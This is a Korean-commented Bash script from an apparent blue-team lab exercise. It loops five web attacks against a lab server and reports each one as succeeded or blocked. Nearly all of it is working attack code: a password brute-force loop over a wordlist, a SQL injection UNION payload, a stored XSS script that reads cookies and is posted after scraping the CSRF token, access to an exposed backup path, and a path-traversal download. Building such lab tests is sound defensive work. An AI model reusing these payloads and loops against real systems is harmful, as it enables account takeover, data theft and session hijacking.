#!/usr/bin/env bash
# Blue Team Quest 3주차 보상 퀘스트: V1~V5 공격 자동 반복
# 내 실습 랩(192.168.77.100)에서만 사용한다.
# 사용법: bash attack.sh [반복 횟수]   (같은 폴더에 pw.txt 필요)

# ===== 직접 채우는 곳 (___ 를 바꾼다) =====
V1_USER="admin"     # V1: 비밀번호를 알아낼 아이디
V2_QUERY="' UNION SELECT secret FROM secrets --"    # V2: 검색창에 넣을 문자열
V3_BODY='<script>alert(document.cookie)</script>'     # V3: 글 내용에 넣을 스크립트
V4_PATH="/backup/flag.txt"     # V4: 플래그 파일의 주소 (/ 로 시작)
V5_FILE="../secret_flag.txt"     # V5: 다운로드할 파일 이름
# ==========================================

T="http://192.168.77.100"
ROUNDS="${1:-1}"
cd "$(dirname "$0")" || exit 1

for v in "$V1_USER" "$V2_QUERY" "$V3_BODY" "$V4_PATH" "$V5_FILE"; do
  [ "$v" = "___" ] && { echo "아직 안 채운 ___ 가 있습니다."; exit 1; }
done
[ -s pw.txt ] || { echo "pw.txt 가 없습니다."; exit 1; }

read -r -s -p "user1 비밀번호: " PW; echo
C=$(mktemp); A=$(mktemp); trap 'rm -f "$C" "$A"' EXIT   # 쿠키 파일, 끝나면 삭제

# login 아이디 비밀번호 쿠키파일 -> 상태 코드 출력
login() {
  curl -s -o /dev/null -w "%{http_code}" -c "$3" \
    --data-urlencode "username=$1" --data-urlencode "password=$2" "$T/login"
}

# result 이름 응답내용 찾을글자 -> 응답에 그 글자가 있으면 성공
result() {
  if grep -qF -- "$3" <<< "$2"; then echo "  $1: 성공"; else echo "  $1: 차단"; fi
}

for ((i = 1; i <= ROUNDS; i++)); do
  echo "[$i/$ROUNDS] $(date '+%F %T')"

  code=$(login user1 "$PW" "$C")
  [ "$code" = "302" ] || { echo "user1 로그인 실패 ($code)"; exit 1; }
  echo "  $(curl -s "$T/login" | grep -o 'MODE: [A-Z]*')"

  # V4 디렉터리 노출
  result "V4 디렉터리 노출" "$(curl -s "$T$V4_PATH")" "FLAG{"

  # V5 경로 조작
  result "V5 경로 조작" "$(curl -s -b "$C" "$T/download?file=$V5_FILE")" "FLAG{"

  # V2 SQL 인젝션
  result "V2 SQL 인젝션" "$(curl -s -G -b "$C" --data-urlencode "q=$V2_QUERY" "$T/search")" "FLAG{"

  # V3 저장형 XSS: 글을 올린 뒤, 스크립트가 바뀌지 않고 그대로 출력되는지 본다
  token=$(curl -s -b "$C" "$T/board/write" | grep -o 'csrf_token" value="[^"]*' | cut -d'"' -f3)
  page=$(curl -s -L -b "$C" --data-urlencode "csrf_token=$token" \
    --data-urlencode "title=auto test" --data-urlencode "body=$V3_BODY" "$T/board/write")
  result "V3 저장형 XSS" "$page" "$V3_BODY"

  # V1 무차별 대입: 맞히거나 잠길 때까지 시도
  n=0; page=""
  while read -r p; do
    n=$((n + 1))
    code=$(login "$V1_USER" "$p" "$A")
    [ "$code" = "302" ] && { page=$(curl -s -b "$A" "$T/admin"); break; }
    [ "$code" = "429" ] && break
  done < pw.txt
  result "V1 무차별 대입 (${n}번 시도, 마지막 응답 $code)" "$page" "FLAG{"
done
